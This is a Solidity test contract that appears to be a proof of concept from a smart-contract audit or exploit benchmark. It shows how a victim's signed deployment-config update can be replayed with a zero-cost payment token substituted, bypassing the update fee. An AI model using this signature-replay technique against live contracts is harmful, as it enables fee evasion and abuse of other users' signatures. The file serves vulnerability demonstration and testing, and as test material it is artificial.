// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_112_L03_r1 is ExhibitHarness {
    MockERC20 internal zeroCostToken;

    function _setupPayments() private {
        zeroCostToken = new MockERC20();

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100);

        blueprint.addPaymentAddress(address(zeroCostToken));
        blueprint.setCreateAgentTokenCost(address(zeroCostToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(zeroCostToken), 0);
    }

    function _createAgent(address alice) private returns (bytes32 requestID) {
        vm.prank(alice);
        requestID = blueprint.createAgentWithToken(
            projectId, "proposal", workerAddress, "server", address(mockToken)
        );
    }

    function _firstUpdate(address alice, bytes32 requestID, string memory config1)
        private
        returns (bytes memory sig)
    {
        address signer;
        (sig, signer) = generateSignature(projectId, config1, "app.crestal.network");
        require(signer == alice, "signer mismatch");

        mockToken.mint(alice, 1000);
        vm.prank(alice);
        mockToken.approve(address(blueprint), type(uint256).max);

        vm.prank(alice);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projectId, requestID, config1, sig
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _setupPayments();

        address alice = vm.addr(0xA11CE);
        bytes32 requestID = _createAgent(alice);

        string memory config1 = "config-v1";
        bytes memory sig = _firstUpdate(alice, requestID, config1);

        vm.prank(workerAddress);
        blueprint.submitProofOfDeployment(projectId, requestID, "proof1");

        bytes memory replayData = abi.encodeWithSignature(
            "updateWorkerDeploymentConfigWithSig(address,bytes32,bytes32,string,bytes)",
            address(zeroCostToken),
            projectId,
            requestID,
            config1,
            sig
        );

        bool ok = _bypass("replayWithSubstitutedToken", address(blueprint), replayData);
        assertTrue(ok, "replay failed");

        vm.prank(workerAddress);
        blueprint.submitProofOfDeployment(projectId, requestID, "proof2");
        assertEq(blueprint.getDeploymentProof(requestID), "proof2");
    }
}
